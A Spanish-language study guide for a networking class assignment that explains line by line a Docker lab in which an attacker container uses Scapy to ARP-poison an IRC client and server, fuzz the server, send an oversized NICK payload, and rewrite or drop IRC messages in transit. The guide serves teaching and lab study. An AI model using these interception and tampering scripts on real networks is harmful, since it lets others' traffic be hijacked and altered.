# Explicación del código — Tarea 3

Documento de apoyo: qué hace cada comando y cada línea de los scripts. Útil
para el informe y para defender la tarea.

---

## 1. Dockerfile.scapy (la imagen del atacante)

```dockerfile
FROM python:3.11-slim
```
Imagen base: Python 3.11 en su versión ligera (`slim`). Trae Python y pip, sin
paquetes de más. Scapy es Python puro, así que con esto basta.

```dockerfile
RUN apt-get update && apt-get install -y tcpdump iproute2 net-tools \
    && rm -rf /var/lib/apt/lists/*
```
Instala utilidades de red para inspeccionar en vivo (`tcpdump` para capturar,
`iproute2`/`net-tools` para ver interfaces y direcciones). El `rm -rf` al final
borra la caché de apt para que la imagen pese menos.

```dockerfile
RUN pip install --no-cache-dir scapy
```
Instala Scapy. `--no-cache-dir` evita guardar la caché de pip (imagen más chica).

```dockerfile
WORKDIR /opt
COPY *.py ./
```
`WORKDIR /opt` fija la carpeta de trabajo dentro del contenedor. `COPY *.py ./`
copia todos los scripts de Scapy a esa carpeta, para tenerlos disponibles.

```dockerfile
CMD ["bash"]
```
Al iniciar el contenedor abre una terminal Bash en vez de ejecutar algo
automático: todo se hace a mano.

---

## 2. Comandos de Docker

```bash
docker build -t scapy-mitm -f Dockerfile.scapy .
```
Construye la imagen. `-t scapy-mitm` le pone nombre; `-f Dockerfile.scapy`
indica qué Dockerfile usar; el `.` es el contexto (la carpeta actual).

```bash
docker run -it --rm --name atacante --network red-irc --ip 172.20.0.30 \
    --cap-add=NET_ADMIN --cap-add=NET_RAW scapy-mitm bash
```
Levanta el contenedor atacante.
- `--network red-irc --ip 172.20.0.30`: lo conecta a la misma red del cliente y
  servidor con una IP fija, para que pueda hablarles.
- `--cap-add=NET_ADMIN`: permite tocar configuración de red (ARP, rutas).
- `--cap-add=NET_RAW`: permite enviar paquetes crudos (lo que necesita Scapy).

```bash
--sysctl net.ipv4.ip_forward=0      # bandera del docker run
```
Apaga el reenvío automático del kernel. Con `0`, el kernel NO reenvía solo los
paquetes interceptados: lo hace nuestro script (con `sendp`, a nivel de enlace,
que no depende de este valor). Así controlamos cada paquete.

Si queda en `1`, el kernel reenvía el paquete ORIGINAL en paralelo a tu script,
que manda el modificado. Los dos llegan con el mismo número de secuencia TCP:
se producen duplicados, retransmisiones e incluso ICMP Redirect, y la
modificación no pega (el servidor se queda con el original).

**Importante:** este valor NO se puede cambiar con `echo 0 > /proc/.../ip_forward`
dentro del contenedor, porque Docker monta `/proc/sys` como SOLO LECTURA
(`Read-only file system`). Por eso se fija al crear el contenedor con la bandera
`--sysctl net.ipv4.ip_forward=0` del `docker run`. `net.ipv4.ip_forward` es un
parámetro "namespaced" (propio de cada contenedor), así que Docker permite
fijarlo así. Verifica dentro con `cat /proc/sys/net/ipv4/ip_forward`.

### docker run vs docker exec (abrir varias terminales en el atacante)

Esta distinción es clave y es un error típico. Ambos abren una terminal, pero
hacen cosas MUY distintas:

- **`docker run ... imagen bash`**: CREA e inicia un contenedor NUEVO a partir
  de la imagen. Cada `docker run` = un contenedor distinto, con su propio
  sistema de archivos, su propia IP y su propia red. Si lo corres dos veces,
  tienes DOS atacantes separados que no comparten absolutamente nada (ni el
  tráfico, ni el `arp_mitm`, ni las variables de Scapy).

- **`docker exec -it atacante bash`**: ejecuta un comando (aquí, abre una shell)
  DENTRO de un contenedor que YA está corriendo. No crea nada: entra al mismo
  contenedor `atacante`. Es como abrir otra pestaña de la misma máquina.

Por eso, para tener varias terminales sobre el mismo atacante:
```bash
docker run -it --rm --name atacante ... scapy-mitm bash   # UNA vez: crea el atacante (T4)
docker exec -it atacante bash                              # cada terminal extra (T3): MISMO atacante
```

Consecuencia práctica: si abres T3 con `docker run` en vez de `docker exec`,
quedas en otro contenedor con otra IP y otra red. El `sniff` de esa terminal no
ve el tráfico del primero, y por eso parece que "no captura nada". La solución
es usar `docker exec` para todas las terminales extra del atacante.

Flags compartidos:
- `-i` (interactivo) y `-t` (terminal): en ambos comandos permiten escribir y
  ver la salida como en una consola normal.
- `--rm` (solo en `run`): borra el contenedor al salir.

---

## 3. Preparación en la consola de Scapy

```python
cli, srv = "172.20.0.20", "172.20.0.10"
```
Guarda las IP del cliente y del servidor en variables, para no repetirlas.

```python
mc, ms = getmacbyip(cli), getmacbyip(srv)
```
`getmacbyip(ip)` pregunta por ARP "¿quién tiene esta IP?" y devuelve su
dirección MAC. Guardamos la MAC del cliente (`mc`) y del servidor (`ms`): las
necesitamos para reenviar los paquetes al destino físico correcto.

```python
yo = get_if_hwaddr(conf.iface)
```
`conf.iface` es la interfaz de red por defecto del atacante (normalmente
`eth0`). `get_if_hwaddr(...)` devuelve NUESTRA propia MAC. Sirve para reconocer
y descartar los paquetes que nosotros mismos reenviamos (evita bucles).

---

## 4. El ataque de posición: arp_mitm

```python
arp_mitm("172.20.0.20", "172.20.0.10")
```
Función integrada de Scapy. Hace el "envenenamiento ARP" en las dos direcciones:
le dice al cliente que la MAC del servidor es la nuestra, y al servidor que la
MAC del cliente también es la nuestra. Resultado: ambos nos mandan su tráfico a
nosotros, que quedamos en el medio. Al cortar con Ctrl+C, restaura las tablas
ARP reales automáticamente.

---

## 5. Las 2 inyecciones (fuzzing)

```python
send(IP(dst="172.20.0.10")/fuzz(TCP(dport=6667)), count=20)
```
- `IP(dst="172.20.0.10")`: capa IP con destino el servidor.
- `TCP(dport=6667)`: capa TCP hacia el puerto de IRC.
- `fuzz(...)`: rellena con valores ALEATORIOS todos los campos que no fijamos
  (flags, número de secuencia, puertos de origen, etc.).
- `send(...)`: envía el paquete a nivel IP (capa 3). `count=20`: manda 20.
- El `/` une capas: construye el paquete apilando IP + TCP.

```python
send(IP(dst="172.20.0.10")/TCP(dport=6667,flags="PA")/Raw(b"NICK "+b"A"*2000+b"\r\n"))
```
- `flags="PA"`: banderas PSH+ACK, como un paquete de datos normal.
- `Raw(b"NICK " + b"A"*2000 + b"\r\n")`: la carga útil. Un comando `NICK` con
  2000 letras "A", muy por encima del límite de 512 bytes del estándar IRC
  (RFC 1459). Sirve para ver cómo reacciona el servidor a un comando enorme.
- `b"..."`: indica bytes (no texto); `\r\n` es el fin de línea que IRC exige.

---

## 6. Los scripts de modificación (mod_privmsg.py, mod_nick.py, mod_pong.py)

Todos comparten la misma estructura. Lo explico con `mod_privmsg.py`:

```python
def mod_privmsg(p):
```
Define la función que se ejecutará por CADA paquete capturado. `p` es el paquete.

```python
    if not (p.haslayer(IP) and p.haslayer(TCP)) or p[Ether].src == yo:
        return
```
- `p.haslayer(IP)` / `p.haslayer(TCP)`: comprueba que el paquete tenga esas
  capas. Si no es TCP/IP, lo ignora.
- `p[Ether].src == yo`: si el paquete tiene NUESTRA MAC de origen, es uno que
  nosotros ya reenviamos; lo descartamos para no entrar en bucle.
- `return`: corta el procesamiento de ese paquete.

```python
    dst = ms if p[IP].dst == srv else (mc if p[IP].dst == cli else None)
    if dst is None:
        return
```
Decide la MAC de destino para reenviar: si el paquete va al servidor, usa su MAC
(`ms`); si va al cliente, la del cliente (`mc`). Si no es tráfico entre ellos,
lo ignora.

```python
    if p.haslayer(Raw) and b"PRIVMSG" in p[Raw].load:
```
- `p.haslayer(Raw)`: ¿el paquete trae carga útil (datos de aplicación)?
- `p[Raw].load`: esa carga, en bytes (ej. `b"PRIVMSG #redes :hola\r\n"`).
- `b"PRIVMSG" in ...`: ¿contiene el comando que queremos modificar?

```python
        c = p[Raw].load.replace(b"PRIVMSG", b"QUIT   ", 1)
```
Reemplaza `PRIVMSG` por `QUIT   ` (con espacios para que mida lo mismo: 7
bytes). El `1` significa "solo la primera aparición". Mantener el largo es clave:
si cambia, los números de secuencia de TCP se desincronizan y la conexión cae.

```python
        print("ORIG:", p[Raw].load, "-> MOD:", c)
```
Muestra en pantalla el antes y el después, para evidenciar el cambio.

```python
        p[Raw].load = c
        del p[IP].len, p[IP].chksum, p[TCP].chksum
```
- `p[Raw].load = c`: aplica la carga modificada al paquete.
- `del ...`: borra el largo IP y los checksums de IP y TCP. Al borrarlos, Scapy
  los vuelve a calcular solos al enviar; si no, irían mal y el paquete se
  descartaría.

```python
    sendp(Ether(dst=dst) / p[IP], verbose=0)
```
Reenvía el paquete (modificado o no) hacia su destino real.
- `sendp(...)`: envía a nivel de enlace (capa 2), por eso arma la trama Ethernet.
- `Ether(dst=dst)`: trama Ethernet con la MAC destino correcta; Scapy pone
  nuestra MAC como origen automáticamente.
- `/ p[IP]`: encima pega el paquete IP original (ya modificado).
- `verbose=0`: sin mensajes de Scapy por cada envío.

```python
sniff(filter="tcp port 6667", prn=mod_privmsg, store=0)
```
- `sniff(...)`: captura tráfico de la red.
- `filter="tcp port 6667"`: solo paquetes del puerto de IRC (filtro BPF).
- `prn=mod_privmsg`: por cada paquete capturado, llama a nuestra función.
- `store=0`: no guarda los paquetes en memoria (los procesa y los suelta).

### Diferencias de cada archivo
- **mod_privmsg.py**: busca `PRIVMSG` y lo cambia por `QUIT`.
- **mod_nick.py**: detecta cualquier `NICK <algo>`, extrae el apodo escrito
  (`p[Raw].load[5:].split(...)`) y lo reemplaza por `intruso...` recortado al
  mismo largo (`(b"intruso"*4)[:len(nick)]`).
- **mod_pong.py**: si el paquete contiene `PONG`, hace `return` SIN reenviarlo:
  el paquete se pierde y el otro extremo cree que la conexión murió.

---

## 7. El truco de exec()

```python
exec(open("mod_privmsg.py").read())
```
`open(...).read()` lee el archivo como texto y `exec(...)` lo ejecuta DENTRO de
la consola actual. Por eso las funciones del archivo pueden usar las variables
`cli`, `srv`, `mc`, `ms`, `yo` que definiste a mano: comparten el mismo espacio.
Si en vez de `exec` usaras `import`, la función buscaría esas variables en su
propio archivo y daría error.

---

## 8. Ver el tráfico (sniff) en la consola

```python
pkts = sniff(iface="eth0", filter="tcp port 6667", count=20)
```
Captura 20 paquetes del puerto 6667 y los guarda en `pkts`.

```python
pkts.summary()     # una línea por paquete (como la lista de Wireshark)
pkts[0].show()     # desglose campo por campo (panel de detalle)
hexdump(pkts[0])   # vista hexadecimal (panel de bytes)
wrpcap("evidencia_tarea3.pcap", pkts)   # guarda a archivo para abrir en Wireshark
```
Son las formas de inspeccionar lo capturado en texto, y de exportarlo a un
`.pcap` que luego abres en Wireshark para las figuras del informe.
